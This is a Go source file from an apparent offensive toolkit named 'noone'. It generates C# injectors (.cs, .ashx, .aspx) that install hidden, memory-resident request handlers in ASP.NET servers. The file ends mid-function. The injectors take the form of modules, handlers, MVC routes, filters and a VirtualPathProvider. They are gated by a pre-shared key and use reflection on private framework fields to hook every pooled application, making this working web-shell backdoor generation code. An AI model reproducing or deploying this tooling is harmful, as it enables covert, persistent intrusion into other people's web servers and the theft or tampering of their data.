package dotnetgen

import (
	"cmp"
	"html"
	"slices"
	"strings"

	"noone/internal/builder/hooks"
	"noone/internal/comm/traffic"
)

type GenerateRequest struct {
	PSKHex         string
	KeyTag         string
	SiteBaseIDHex  string
	TrafficProfile traffic.TrafficProfile
	Options        *hooks.DotNetOptions
}

func Generate(req GenerateRequest) (*Result, error) {
	opts, err := NormalizeOptions(req.Options)
	if err != nil {
		return nil, err
	}
	if opts.Mode != ModeAdvanced {
		return nil, newError("invalid_mode", "mode", "advanced generation requires mode advanced")
	}
	opts = resolveIdentity(opts)
	methods := effectiveHTTPMethods(opts, req.TrafficProfile)
	runtimeSource, err := renderRuntimeSource(req, opts, methods)
	if err != nil {
		return nil, err
	}
	content, err := renderPackedArtifact(req, opts, methods, runtimeSource)
	if err != nil {
		return nil, err
	}
	filename := componentClassName(opts) + artifactExtension(opts.Packer)
	deployGuide, rollbackGuide := renderGuides(opts, methods, filename)
	sha := hooks.SHA256HexString(content)
	artifact := Artifact{
		Filename:    filename,
		ContentType: "text/plain; charset=utf-8",
		Encoding:    "utf8",
		Content:     content,
		SHA256:      sha,
	}
	tier, suite := hooks.DotNetTargetTier(opts.TargetVersion)
	return &Result{
		Profile:              opts.Container + "/" + opts.Component,
		Packer:               opts.Packer,
		Filename:             artifact.Filename,
		ContentType:          artifact.ContentType,
		Content:              artifact.Content,
		DeployGuide:          deployGuide,
		RollbackGuide:        rollbackGuide,
		SHA256:               artifact.SHA256,
		Artifacts:            []Artifact{artifact},
		TargetVersion:        opts.TargetVersion,
		TargetTier:           tier,
		PreferredCipherSuite: suite,
	}, nil
}

func renderPackedArtifact(req GenerateRequest, opts Options, methods []string, runtimeSource string) (string, error) {
	if opts.Container == ContainerASPNETCore {
		componentSource := renderCoreComponent(opts, methods)
		if componentSource == "" {
			return "", newError("unsupported_component", "component", "component %q is not supported by container %q", opts.Component, opts.Container)
		}
		return mergeCSharpCompilationUnit(componentSource, runtimeSource), nil
	}
	switch opts.Packer {
	case PackerCS:
		componentSource := renderFrameworkComponent(opts, methods, false)
		if componentSource == "" {
			return "", newError("unsupported_component", "component", "component %q is not supported by container %q", opts.Component, opts.Container)
		}
		return mergeCSharpCompilationUnit(componentSource, runtimeSource), nil
	case PackerASHX:
		return renderFrameworkAshxInjector(req, opts, methods, runtimeSource)
	case PackerASPX:
		return renderFrameworkAspxInjector(req, opts, methods, runtimeSource)
	default:
		return "", newError("unsupported_packer", "packer", "packer %q is not supported by %s/%s", opts.Packer, opts.Container, opts.Component)
	}
}

func renderRuntimeSource(req GenerateRequest, opts Options, methods []string) (string, error) {
	target := &hooks.DotNetOptions{
		TargetVersion:  opts.TargetVersion,
		AllowedMethods: methods,
	}
	if opts.Container == ContainerASPNETCore {
		built, err := hooks.GenerateDotNetWithOptions(req.PSKHex, req.KeyTag, req.SiteBaseIDHex, req.TrafficProfile, target)
		if err != nil {
			return "", err
		}
		return built.Content, nil
	}
	built, err := hooks.GenerateDotNetAshxWithOptions(req.PSKHex, req.KeyTag, req.SiteBaseIDHex, req.TrafficProfile, target)
	if err != nil {
		return "", err
	}
	return stripAshxDirective(built.Content), nil
}

func stripAshxDirective(source string) string {
	trimmed := strings.TrimLeft(source, " \t\r\n")
	if !strings.HasPrefix(trimmed, "<%@") {
		return source
	}
	if _, rest, found := strings.Cut(trimmed, "\n"); found {
		return strings.TrimLeft(rest, "\r\n")
	}
	return ""
}

func splitUsingsAndBody(source string) ([]string, string) {
	lines := strings.Split(strings.ReplaceAll(source, "\r\n", "\n"), "\n")
	usings := make([]string, 0, 16)
	bodyStart := 0
	for i, raw := range lines {
		trimmed := strings.TrimSpace(raw)
		if trimmed == "" {
			bodyStart = i + 1
			continue
		}
		if strings.HasPrefix(trimmed, "using ") && strings.HasSuffix(trimmed, ";") && !strings.Contains(trimmed, "(") && !strings.Contains(trimmed, "=") {
			ns := strings.TrimSpace(strings.TrimSuffix(strings.TrimPrefix(trimmed, "using "), ";"))
			if ns != "" {
				usings = append(usings, ns)
			}
			bodyStart = i + 1
			continue
		}
		bodyStart = i
		break
	}
	body := strings.TrimSpace(strings.Join(lines[bodyStart:], "\n"))
	return usings, body
}

func sortUniqueNamespaces(lists ...[]string) []string {
	seen := make(map[string]struct{}, 16)
	out := make([]string, 0, 16)
	for _, list := range lists {
		for _, ns := range list {
			ns = strings.TrimSpace(ns)
			if ns == "" {
				continue
			}
			if _, ok := seen[ns]; ok {
				continue
			}
			seen[ns] = struct{}{}
			out = append(out, ns)
		}
	}
	rank := func(ns string) int {
		if ns == "System" {
			return 0
		}
		if strings.HasPrefix(ns, "System.") {
			return 1
		}
		if strings.HasPrefix(ns, "Microsoft.") {
			return 2
		}
		return 3
	}
	slices.SortFunc(out, func(a, b string) int {
		return cmp.Or(cmp.Compare(rank(a), rank(b)), cmp.Compare(a, b))
	})
	return out
}

func mergeCSharpCompilationUnit(fragments ...string) string {
	allUsings := make([][]string, 0, len(fragments))
	bodies := make([]string, 0, len(fragments))
	for _, frag := range fragments {
		u, b := splitUsingsAndBody(frag)
		allUsings = append(allUsings, u)
		if b != "" {
			bodies = append(bodies, b)
		}
	}
	sorted := sortUniqueNamespaces(allUsings...)
	var b strings.Builder
	for _, ns := range sorted {
		b.WriteString("using ")
		b.WriteString(ns)
		b.WriteString(";\n")
	}
	if len(sorted) > 0 {
		b.WriteByte('\n')
	}
	b.WriteString(strings.Join(bodies, "\n\n"))
	b.WriteByte('\n')
	return b.String()
}

func componentClassName(opts Options) string {
	if opts.Component == ComponentMVCController {
		return mvcControllerClassName(opts)
	}
	return opts.ClassName
}

func effectiveHTTPMethods(opts Options, tp traffic.TrafficProfile) []string {
	if len(opts.HTTPMethods) > 0 {
		return append([]string(nil), opts.HTTPMethods...)
	}
	if method := strings.ToUpper(strings.TrimSpace(tp.Request.Method)); method != "" {
		return []string{method}
	}
	return []string{"POST"}
}

func quoteCS(value string, scriptBlock bool) string {
	if scriptBlock {
		return hooks.QuoteScriptBlockDoubleString(value)
	}
	return hooks.QuoteDoubleString(value)
}

func csharpStringArray(items []string, scriptBlock bool) string {
	quoted := make([]string, 0, len(items))
	for _, item := range items {
		quoted = append(quoted, quoteCS(item, scriptBlock))
	}
	return "new string[] { " + strings.Join(quoted, ", ") + " }"
}

func frameworkMethodChecks(methodExpr string, methods []string, scriptBlock bool) string {
	checks := make([]string, 0, len(methods))
	for _, method := range methods {
		checks = append(checks, "string.Equals("+methodExpr+", "+quoteCS(method, scriptBlock)+", StringComparison.OrdinalIgnoreCase)")
	}
	return strings.Join(checks, " || ")
}

func staticRoutePrefix(pattern string) string {
	p := "/" + strings.TrimPrefix(strings.TrimSpace(pattern), "/")
	if idx := strings.IndexByte(p, '{'); idx >= 0 {
		p = p[:idx]
	}
	return stripTrailingPathSlash(p)
}

const frameworkPathMatchesMethod = `private static bool PathMatches(string path, string prefix)
{
if (string.IsNullOrEmpty(path)) return false;
if (prefix == "/") return path[0] == '/';
return path.StartsWith(prefix, StringComparison.OrdinalIgnoreCase) && (path.Length == prefix.Length || path[prefix.Length] == '/');
}`

func applyTemplate(source string, replacements ...string) string {
	return strings.NewReplacer(replacements...).Replace(source)
}

func controllerActionName(opts Options) string {
	if opts.ActionName != "" {
		return opts.ActionName
	}
	return "Invoke"
}

func frameworkComponentInnerBody(opts Options, methods []string, scriptBlock bool) (usings []string, body string) {
	runtimeRef := "global::NoOneAspNetHandler"
	classNameExpr := "GetType().FullName"
	if scriptBlock && opts.Packer == PackerASPX {
		runtimeRef = "NoOneAspNetHandler"
		classNameExpr = quoteCS(opts.Namespace+"."+componentClassName(opts), true)
	}
	switch opts.Component {
	case ComponentHTTPModule:
		usings = []string{"System", "System.Threading", "System.Web"}
		body = applyTemplate(`public sealed class __CLASS__ : IHttpModule
{
private readonly __RUNTIME__ inner = new __RUNTIME__();
private static volatile bool enabled = true;
private static int registered;
public __CLASS__() { RegisterOnce(this); }
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return __CLASS_NAME_EXPR__; } }
public string URLPattern { get { return __URL__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
public string RemovalMode { get { return "disable"; } }
public bool Enabled { get { return enabled; } set { enabled = value; } }
public void Init(HttpApplication application)
{
application.BeginRequest += delegate(object sender, EventArgs args)
{
HttpContext context = ((HttpApplication)sender).Context;
if (enabled && Matches(context)) Dispatch(context);
};
}
public bool Dispatch(HttpContext context)
{
if (context == null || !enabled || !Matches(context)) return false;
return inner.TryProcessRequest(context);
}
public bool MatchesRequest(string path, string method)
{
return PathMatches(path, __URL__) && (__METHOD_CHECKS_VAR__);
}
private bool Matches(HttpContext context)
{
return context != null && MatchesRequest(context.Request.Path, context.Request.HttpMethod);
}
`+frameworkPathMatchesMethod+`
private static void RegisterOnce(__CLASS__ instance)
{
if (Interlocked.Exchange(ref registered, 1) == 0) __RUNTIME__.RegisterManagedContainerComponent(instance);
}
public void Dispose() { }
}`,
			"__RUNTIME__", runtimeRef,
			"__CLASS__", opts.ClassName,
			"__DISPLAY__", quoteCS(opts.ClassName, scriptBlock),
			"__CLASS_NAME_EXPR__", classNameExpr,
			"__URL__", quoteCS(opts.URLPattern, scriptBlock),
			"__METHODS_ARRAY__", csharpStringArray(methods, scriptBlock),
			"__METHOD_CHECKS_VAR__", frameworkMethodChecks("method", methods, scriptBlock),
		)
	case ComponentHTTPHandler:
		usings = []string{"System", "System.Threading", "System.Web"}
		if opts.Async {
			body = applyTemplate(`public sealed class __CLASS__ : IHttpAsyncHandler
{
private readonly __RUNTIME__ inner = new __RUNTIME__();
private static volatile bool enabled = true;
private static int registered;
public __CLASS__() { RegisterOnce(this); }
public bool IsReusable { get { return inner.IsReusable; } }
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return __CLASS_NAME_EXPR__; } }
public string URLPattern { get { return __URL__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
public string RemovalMode { get { return "disable"; } }
public bool Enabled { get { return enabled; } set { enabled = value; } }
public void ProcessRequest(HttpContext context)
{
if (!enabled || !Matches(context))
{
context.Response.StatusCode = 404;
return;
}
inner.ProcessRequest(context);
}
public IAsyncResult BeginProcessRequest(HttpContext context, AsyncCallback cb, object state)
{
ProcessRequest(context);
ProcessAsyncResult ar = new ProcessAsyncResult(state);
if (cb != null) cb(ar);
return ar;
}
public void EndProcessRequest(IAsyncResult result)
{
}
public bool MatchesRequest(string path, string method)
{
return PathMatches(path, __URL__) && (__METHOD_CHECKS_VAR__);
}
private bool Matches(HttpContext context)
{
return context != null && MatchesRequest(context.Request.Path, context.Request.HttpMethod);
}
`+frameworkPathMatchesMethod+`
private static void RegisterOnce(__CLASS__ instance)
{
if (Interlocked.Exchange(ref registered, 1) == 0) __RUNTIME__.RegisterManagedContainerComponent(instance);
}
private sealed class ProcessAsyncResult : IAsyncResult
{
private readonly object state;
private ManualResetEvent waitHandle;
public ProcessAsyncResult(object state)
{
this.state = state;
}
public object AsyncState { get { return state; } }
public WaitHandle AsyncWaitHandle
{
get
{
if (waitHandle == null) waitHandle = new ManualResetEvent(true);
return waitHandle;
}
}
public bool CompletedSynchronously { get { return true; } }
public bool IsCompleted { get { return true; } }
}
}`,
				"__RUNTIME__", runtimeRef,
				"__CLASS__", opts.ClassName,
				"__DISPLAY__", quoteCS(opts.ClassName, scriptBlock),
				"__CLASS_NAME_EXPR__", classNameExpr,
				"__URL__", quoteCS(opts.URLPattern, scriptBlock),
				"__METHODS_ARRAY__", csharpStringArray(methods, scriptBlock),
				"__METHOD_CHECKS_VAR__", frameworkMethodChecks("method", methods, scriptBlock),
			)
		} else {
			body = applyTemplate(`public sealed class __CLASS__ : IHttpHandler
{
private readonly __RUNTIME__ inner = new __RUNTIME__();
private static volatile bool enabled = true;
private static int registered;
public __CLASS__() { RegisterOnce(this); }
public bool IsReusable { get { return inner.IsReusable; } }
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return __CLASS_NAME_EXPR__; } }
public string URLPattern { get { return __URL__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
public string RemovalMode { get { return "disable"; } }
public bool Enabled { get { return enabled; } set { enabled = value; } }
public void ProcessRequest(HttpContext context)
{
if (!enabled || !Matches(context))
{
context.Response.StatusCode = 404;
return;
}
inner.ProcessRequest(context);
}
public bool MatchesRequest(string path, string method)
{
return PathMatches(path, __URL__) && (__METHOD_CHECKS_VAR__);
}
private bool Matches(HttpContext context)
{
return context != null && MatchesRequest(context.Request.Path, context.Request.HttpMethod);
}
`+frameworkPathMatchesMethod+`
private static void RegisterOnce(__CLASS__ instance)
{
if (Interlocked.Exchange(ref registered, 1) == 0) __RUNTIME__.RegisterManagedContainerComponent(instance);
}
}`,
				"__RUNTIME__", runtimeRef,
				"__CLASS__", opts.ClassName,
				"__DISPLAY__", quoteCS(opts.ClassName, scriptBlock),
				"__CLASS_NAME_EXPR__", classNameExpr,
				"__URL__", quoteCS(opts.URLPattern, scriptBlock),
				"__METHODS_ARRAY__", csharpStringArray(methods, scriptBlock),
				"__METHOD_CHECKS_VAR__", frameworkMethodChecks("method", methods, scriptBlock),
			)
		}
	case ComponentMVCRoute:
		usings = []string{"System", "System.Web", "System.Web.Routing"}
		routePattern := strings.TrimPrefix(opts.RoutePattern, "/")
		prefix := staticRoutePrefix(opts.RoutePattern)
		body = applyTemplate(`public sealed class __CLASS__RouteHandler : IRouteHandler
{
public IHttpHandler GetHttpHandler(RequestContext requestContext)
{
return new __CLASS__RouteDispatcher();
}
}

public sealed class __CLASS__RouteDispatcher : IHttpHandler
{
private readonly __RUNTIME__ inner = new __RUNTIME__();
public bool IsReusable { get { return inner.IsReusable; } }
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return __CLASS_NAME_EXPR__; } }
public string URLPattern { get { return __PREFIX__; } }
public string RoutePattern { get { return __ROUTE__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
public void ProcessRequest(HttpContext context)
{
if (!PathMatches(context.Request.Path, __PREFIX__) || !(__METHOD_CHECKS__))
{
context.Response.StatusCode = 404;
return;
}
inner.ProcessRequest(context);
}
`+frameworkPathMatchesMethod+`
}

public sealed class __CLASS__NamedRoute : Route
{
public __CLASS__NamedRoute(string url, IRouteHandler routeHandler) : base(url, routeHandler) { }
public string Name { get { return __ROUTE_NAME__; } }
public string DisplayName { get { return __ROUTE_NAME__; } }
}

public static class __CLASS__
{
public static Route Register(RouteCollection routes)
{
__CLASS__NamedRoute route = new __CLASS__NamedRoute(__ROUTE_PATTERN__, new __CLASS__RouteHandler());
using (routes.GetWriteLock())
{
routes.RouteExistingFiles = true;
for (int i = routes.Count - 1; i >= 0; i--)
{
__CLASS__NamedRoute existing = routes[i] as __CLASS__NamedRoute;
if (existing != null && string.Equals(existing.Name, __ROUTE_NAME__, StringComparison.Ordinal)) routes.RemoveAt(i);
}
routes.Insert(0, route);
}
__RUNTIME__.RegisterManagedContainerComponent(route);
return route;
}
}`,
			"__RUNTIME__", runtimeRef,
			"__CLASS__", opts.ClassName,
			"__DISPLAY__", quoteCS(opts.ClassName+"Route", scriptBlock),
			"__CLASS_NAME_EXPR__", classNameExpr,
			"__PREFIX__", quoteCS(prefix, scriptBlock),
			"__ROUTE__", quoteCS(opts.RoutePattern, scriptBlock),
			"__ROUTE_NAME__", quoteCS(opts.ClassName+"Route", scriptBlock),
			"__ROUTE_PATTERN__", quoteCS(routePattern, scriptBlock),
			"__METHODS_ARRAY__", csharpStringArray(methods, scriptBlock),
			"__METHOD_CHECKS__", frameworkMethodChecks("context.Request.HttpMethod", methods, scriptBlock),
		)
	case ComponentMVCController:
		usings = []string{"System", "System.Web.Mvc"}
		className := componentClassName(opts)
		actionName := controllerActionName(opts)
		prefix := staticRoutePrefix(opts.RoutePattern)
		body = applyTemplate(`public sealed class __CLASS__ : Controller
{
private readonly __RUNTIME__ inner = new __RUNTIME__();
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return __CLASS_NAME_EXPR__; } }
public string URLPattern { get { return __PREFIX__; } }
public string RoutePattern { get { return __ROUTE__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
public ActionResult __ACTION__()
{
System.Web.HttpContext context = System.Web.HttpContext.Current;
if (context == null && base.HttpContext != null && base.HttpContext.ApplicationInstance != null)
{
context = base.HttpContext.ApplicationInstance.Context;
}
if (context == null || !Matches(context)) return new HttpNotFoundResult();
inner.ProcessRequest(context);
return new EmptyResult();
}
private bool Matches(System.Web.HttpContext context)
{
return PathMatches(context.Request.Path, __PREFIX__) && (__METHOD_CHECKS__);
}
`+frameworkPathMatchesMethod+`
}`,
			"__RUNTIME__", runtimeRef,
			"__CLASS__", className,
			"__ACTION__", actionName,
			"__DISPLAY__", quoteCS(className, scriptBlock),
			"__CLASS_NAME_EXPR__", classNameExpr,
			"__PREFIX__", quoteCS(prefix, scriptBlock),
			"__ROUTE__", quoteCS(opts.RoutePattern, scriptBlock),
			"__METHODS_ARRAY__", csharpStringArray(methods, scriptBlock),
			"__METHOD_CHECKS__", frameworkMethodChecks("context.Request.HttpMethod", methods, scriptBlock),
		)
	case ComponentMVCFilter:
		usings = []string{"System", "System.Threading", "System.Web.Mvc"}
		body = applyTemplate(`public sealed class __CLASS__ : IActionFilter
{
private readonly __RUNTIME__ inner = new __RUNTIME__();
private static volatile bool enabled = true;
private static int registered;
public __CLASS__() { RegisterOnce(this); }
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return __CLASS_NAME_EXPR__; } }
public string URLPattern { get { return __URL__; } }
public string RoutePattern { get { return __URL__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
public string RemovalMode { get { return "disable"; } }
public bool Enabled { get { return enabled; } set { enabled = value; } }
public void OnActionExecuting(ActionExecutingContext filterContext)
{
if (!enabled || filterContext == null) return;
System.Web.HttpContext context = System.Web.HttpContext.Current;
if (context == null && filterContext.HttpContext != null && filterContext.HttpContext.ApplicationInstance != null)
{
context = filterContext.HttpContext.ApplicationInstance.Context;
}
if (context == null || !Matches(context)) return;
if (inner.TryProcessRequest(context)) filterContext.Result = new EmptyResult();
}
public void OnActionExecuted(ActionExecutedContext filterContext) { }
private bool Matches(System.Web.HttpContext context)
{
return PathMatches(context.Request.Path, __URL__) && (__METHOD_CHECKS__);
}
`+frameworkPathMatchesMethod+`
private static void RegisterOnce(__CLASS__ instance)
{
if (Interlocked.Exchange(ref registered, 1) == 0) __RUNTIME__.RegisterManagedContainerComponent(instance);
}
}`,
			"__RUNTIME__", runtimeRef,
			"__CLASS__", opts.ClassName,
			"__DISPLAY__", quoteCS(opts.ClassName, scriptBlock),
			"__CLASS_NAME_EXPR__", classNameExpr,
			"__URL__", quoteCS(opts.URLPattern, scriptBlock),
			"__METHODS_ARRAY__", csharpStringArray(methods, scriptBlock),
			"__METHOD_CHECKS__", frameworkMethodChecks("context.Request.HttpMethod", methods, scriptBlock),
		)
	case ComponentVirtualPath:
		usings = []string{"System", "System.IO", "System.Text", "System.Threading", "System.Web", "System.Web.Hosting"}
		body = applyTemplate(`public sealed class __CLASS__ : VirtualPathProvider, IHttpHandler
{
private VirtualPathProvider previous;
private readonly __RUNTIME__ inner = new __RUNTIME__();
private static volatile bool enabled = true;
private static int registered;
public __CLASS__() : this(null) { }
public __CLASS__(VirtualPathProvider previous)
{
this.previous = previous;
RegisterOnce(this);
}
public bool IsReusable { get { return inner.IsReusable; } }
public string DisplayName { get { return __DISPLAY__; } }
public string ClassName { get { return __CLASS_NAME_EXPR__; } }
public string URLPattern { get { return __URL__; } }
public string[] HTTPMethods { get { return __METHODS_ARRAY__; } }
public string RemovalMode { get { return "disable"; } }
public bool Enabled { get { return enabled; } set { enabled = value; } }
public void ProcessRequest(HttpContext context)
{
if (!enabled || !Matches(context))
{
context.Response.StatusCode = 404;
return;
}
inner.ProcessRequest(context);
}
public override bool FileExists(string virtualPath)
{
return (enabled && IsMappedPath(virtualPath)) || ExistingFileExists(virtualPath);
}
public override bool DirectoryExists(string virtualDir)
{
return previous != null ? previous.DirectoryExists(virtualDir) : base.DirectoryExists(virtualDir);
}
public override VirtualFile GetFile(string virtualPath)
{
if (!enabled || !IsMappedPath(virtualPath)) return previous != null ? previous.GetFile(virtualPath) : base.GetFile(virtualPath);
string directive = "\u003c%@ WebHandler Language=\"C#\" Class=\"" + typeof(__CLASS__).AssemblyQualifiedName + "\" %\u003e" + Environment.NewLine;
return new HandlerVirtualFile(virtualPath, Encoding.UTF8.GetBytes(directive));
}
public override VirtualDirectory GetDirectory(string virtualDir)
{
return previous != null ? previous.GetDirectory(virtualDir) : base.GetDirectory(virtualDir);
}
private bool ExistingFileExists(string virtualPath)
{
return previous != null ? previous.FileExists(virtualPath) : base.FileExists(virtualPath);
}
private bool Matches(HttpContext context)
{
return (PathMatches(context.Request.Path, __URL__) || string.Equals(context.Request.Path, __URL__ + ".ashx", StringComparison.OrdinalIgnoreCase)) && (__METHOD_CHECKS__);
}
`+frameworkPathMatchesMethod+`
private static void RegisterOnce(__CLASS__ instance)
{
if (Interlocked.Exchange(ref registered, 1) == 0) __RUNTIME__.RegisterManagedContainerComponent(instance);
}
private bool IsMappedPath(string virtualPath)
{
string value = (virtualPath ?? "").Split('?')[0];
if (value.StartsWith("~", StringComparison.Ordinal)) value = value.Substring(1);
return string.Equals(value, __URL__, StringComparison.OrdinalIgnoreCase)
|| string.Equals(value, __URL__ + ".ashx", StringComparison.OrdinalIgnoreCase);
}
private sealed class HandlerVirtualFile : VirtualFile
{
private readonly byte[] content;
public HandlerVirtualFile(string virtualPath, byte[] content) : base(virtualPath) { this.content = content; }
public override Stream Open() { return new MemoryStream(content, false); }
}
}`,
			"__RUNTIME__", runtimeRef,
			"__CLASS__", opts.ClassName,
			"__DISPLAY__", quoteCS(opts.ClassName, scriptBlock),
			"__CLASS_NAME_EXPR__", classNameExpr,
			"__URL__", quoteCS(opts.URLPattern, scriptBlock),
			"__METHODS_ARRAY__", csharpStringArray(methods, scriptBlock),
			"__METHOD_CHECKS__", frameworkMethodChecks("context.Request.HttpMethod", methods, scriptBlock),
		)
	}
	return usings, body
}

func renderFrameworkComponent(opts Options, methods []string, scriptBlock bool) string {
	usings, body := frameworkComponentInnerBody(opts, methods, scriptBlock)
	if body == "" {
		return ""
	}
	var b strings.Builder
	for _, ns := range usings {
		b.WriteString("using ")
		b.WriteString(ns)
		b.WriteString(";\n")
	}
	b.WriteString("\nnamespace ")
	b.WriteString(opts.Namespace)
	b.WriteString("\n{\n")
	b.WriteString(body)
	b.WriteString("\n}\n")
	return b.String()
}

func injectorClassName(opts Options) string {
	return "__NoOneEntry_" + componentClassName(opts)
}

func frameworkInjectorNeedsRouting(component string) bool {
	return component == ComponentHTTPModule || component == ComponentHTTPHandler || component == ComponentMVCRoute || component == ComponentMVCController
}

func frameworkInjectorMembers(req GenerateRequest, opts Options, methods []string) (extraUsings []string, helpers, installBody string) {
	className := componentClassName(opts)
	markerKey := "noone.mem." + req.SiteBaseIDHex + "." + opts.Component + "." + firstPattern(opts)
	switch opts.Component {
	case ComponentVirtualPath:
		extraUsings = []string{"System.Reflection", "System.Web.Hosting"}
		installBody = applyTemplate(`object existing = AppDomain.CurrentDomain.GetData(__MARKER__);
__CLASS__ active = existing as __CLASS__;
if (active != null && active.Enabled && IsVppActive(active)) return "already_installed";
__CLASS__ provider = new __CLASS__(HostingEnvironment.VirtualPathProvider);
provider.Enabled = true;
RegisterVpp(provider);
AppDomain.CurrentDomain.SetData(__MARKER__, provider);
return "installed";`,
			"__MARKER__", hooks.QuoteScriptBlockDoubleString(markerKey),
			"__CLASS__", className,
		)
		helpers = `private static bool IsVppActive(VirtualPathProvider target)
{
VirtualPathProvider current = HostingEnvironment.VirtualPathProvider;
int guard = 0;
while (current != null && guard++ < 32)
{
if (object.ReferenceEquals(current, target)) return true;
FieldInfo prevField = typeof(VirtualPathProvider).GetField("_previous", BindingFlags.Instance | BindingFlags.NonPublic);
current = prevField == null ? null : prevField.GetValue(current) as VirtualPathProvider;
}
return false;
}
private static void RegisterVpp(VirtualPathProvider provider)
{
try { HostingEnvironment.RegisterVirtualPathProvider(provider); } catch { }
if (IsVppActive(provider)) return;
MethodInfo internalReg = typeof(HostingEnvironment).GetMethod("RegisterVirtualPathProviderInternal", BindingFlags.Static | BindingFlags.NonPublic);
if (internalReg != null)
{
internalReg.Invoke(null, new object[] { provider });
return;
}
FieldInfo envField = typeof(HostingEnvironment).GetField("_theHostingEnvironment", BindingFlags.Static | BindingFlags.NonPublic);
object env = envField == null ? null : envField.GetValue(null);
FieldInfo headField = typeof(HostingEnvironment).GetField("_virtualPathProvider", BindingFlags.Instance | BindingFlags.NonPublic);
if (env != null && headField != null)
{
VirtualPathProvider prev = headField.GetValue(env) as VirtualPathProvider;
FieldInfo prevField = typeof(VirtualPathProvider).GetField("_previous", BindingFlags.Instance | BindingFlags.NonPublic);
if (prevField != null) prevField.SetValue(provider, prev);
headField.SetValue(env, provider);
}
}`
	case ComponentMVCRoute:
		extraUsings = []string{"System.Web.Routing"}
		installBody = applyTemplate(`object existing = AppDomain.CurrentDomain.GetData(__MARKER__);
Route active = existing as Route;
if (active != null && RouteTable.Routes.Contains(active)) return "already_installed";
Route installed = __CLASS__.Register(RouteTable.Routes);
AppDomain.CurrentDomain.SetData(__MARKER__, installed);
return "installed";`,
			"__MARKER__", hooks.QuoteScriptBlockDoubleString(markerKey),
			"__CLASS__", className,
		)
	case ComponentHTTPHandler:
		extraUsings = []string{"System.Web.Routing"}
		trimmedPath := strings.TrimPrefix(opts.URLPattern, "/")
		helpers = applyTemplate(`private sealed class __HandlerBridge : IRouteHandler, IRouteConstraint
{
private readonly __CLASS__ handler;
public __HandlerBridge(__CLASS__ handler) { this.handler = handler; }
public IHttpHandler GetHttpHandler(RequestContext requestContext) { return handler; }
public bool Match(HttpContextBase httpContext, Route route, string parameterName, RouteValueDictionary values, RouteDirection routeDirection)
{
return routeDirection == RouteDirection.IncomingRequest && handler.Enabled && httpContext != null && handler.MatchesRequest(httpContext.Request.Path, httpContext.Request.HttpMethod);
}
}`,
			"__CLASS__", className,
		)
		installBody = applyTemplate(`object existing = AppDomain.CurrentDomain.GetData(__MARKER__);
__CLASS__ active = existing as __CLASS__;
if (active != null && active.Enabled) return "already_installed";
__CLASS__ handler = new __CLASS__();
handler.Enabled = true;
__HandlerBridge bridge = new __HandlerBridge(handler);
RouteValueDictionary constraints = new RouteValueDictionary();
constraints.Add("__nn_gate", bridge);
Route route = new Route(__ROUTE_URL__, null, constraints, bridge);
using (RouteTable.Routes.GetWriteLock())
{
RouteTable.Routes.RouteExistingFiles = true;
RouteTable.Routes.Insert(0, route);
}
AppDomain.CurrentDomain.SetData(__MARKER__, handler);
return "installed";`,
			"__MARKER__", hooks.QuoteScriptBlockDoubleString(markerKey),
			"__CLASS__", className,
			"__ROUTE_URL__", hooks.QuoteScriptBlockDoubleString(trimmedPath),
		)
	case ComponentHTTPModule:
		extraUsings = []string{"System.Collections", "System.Collections.Generic", "System.Reflection", "System.Web.Routing"}
		helpers = applyTemplate(`private static readonly List<WeakReference> HookedApps = new List<WeakReference>();
private static void AttachApplication(HttpApplication app, __CLASS__ module)
{
if (app == null) return;
for (int i = HookedApps.Count - 1; i >= 0; i--)
{
object target = HookedApps[i].Target;
if (target == null) { HookedApps.RemoveAt(i); continue; }
if (object.ReferenceEquals(target, app)) return;
}
HookedApps.Add(new WeakReference(app));
try { module.Init(app); } catch { }
try
{
HttpModuleCollection mods = app.Modules;
if (mods != null && mods.Get(module.DisplayName) == null)
{
MethodInfo baseAdd = typeof(HttpModuleCollection).GetMethod("BaseAdd", BindingFlags.Instance | BindingFlags.NonPublic, null, new Type[] { typeof(string), typeof(object) }, null);
if (baseAdd != null) baseAdd.Invoke(mods, new object[] { module.DisplayName, module });
}
}
catch { }
}
private static void HookApplicationPool(HttpContext context, __CLASS__ module)
{
if (context != null && context.ApplicationInstance != null) AttachApplication(context.ApplicationInstance, module);
try
{
Type factoryType = typeof(HttpApplication).Assembly.GetType("System.Web.HttpApplicationFactory", false);
if (factoryType == null) return;
FieldInfo factoryField = factoryType.GetField("_theApplicationFactory", BindingFlags.Static | BindingFlags.NonPublic);
object factory = factoryField == null ? null : factoryField.GetValue(null);
if (factory == null) return;
FieldInfo freeListField = factoryType.GetField("_freeList", BindingFlags.Instance | BindingFlags.NonPublic);
IEnumerable freeList = freeListField == null ? null : freeListField.GetValue(factory) as IEnumerable;
if (freeList == null) return;
foreach (object item in freeList) AttachApplication(item as HttpApplication, module);
}
catch { }
}
private sealed class __ModuleRouteFallback : RouteBase, IRouteHandler, IHttpHandler
{
private readonly __CLASS__ module;
public __ModuleRouteFallback(__CLASS__ module) { this.module = module; }
public bool IsReusable { get { return true; } }
public IHttpHandler GetHttpHandler(RequestContext requestContext) { return this; }
public void ProcessRequest(HttpContext context) { module.Dispatch(context); }
public override RouteData GetRouteData(HttpContextBase httpContext)
{
if (!module.Enabled || httpContext == null || !module.MatchesRequest(httpContext.Request.Path, httpContext.Request.HttpMethod)) return null;
HttpContext context = HttpContext.Current;
if (context == null && httpContext.ApplicationInstance != null) context = httpContext.ApplicationInstance.Context;
if (context != null && !module.Dispatch(context)) return null;
return new RouteData(this, this);
}
public override VirtualPathData GetVirtualPath(RequestContext requestContext, RouteValueDictionary values) { return null; }
}`,
			"__CLASS__", className,
		)
		installBody = applyTemplate(`object existing = AppDomain.CurrentDomain.GetData(__MARKER__);
__CLASS__ active = existing as __CLASS__;
if (active != null && active.Enabled) return "already_installed";
__CLASS__ module = new __CLASS__();
module.Enabled = true;
HookApplicationPool(context, module);
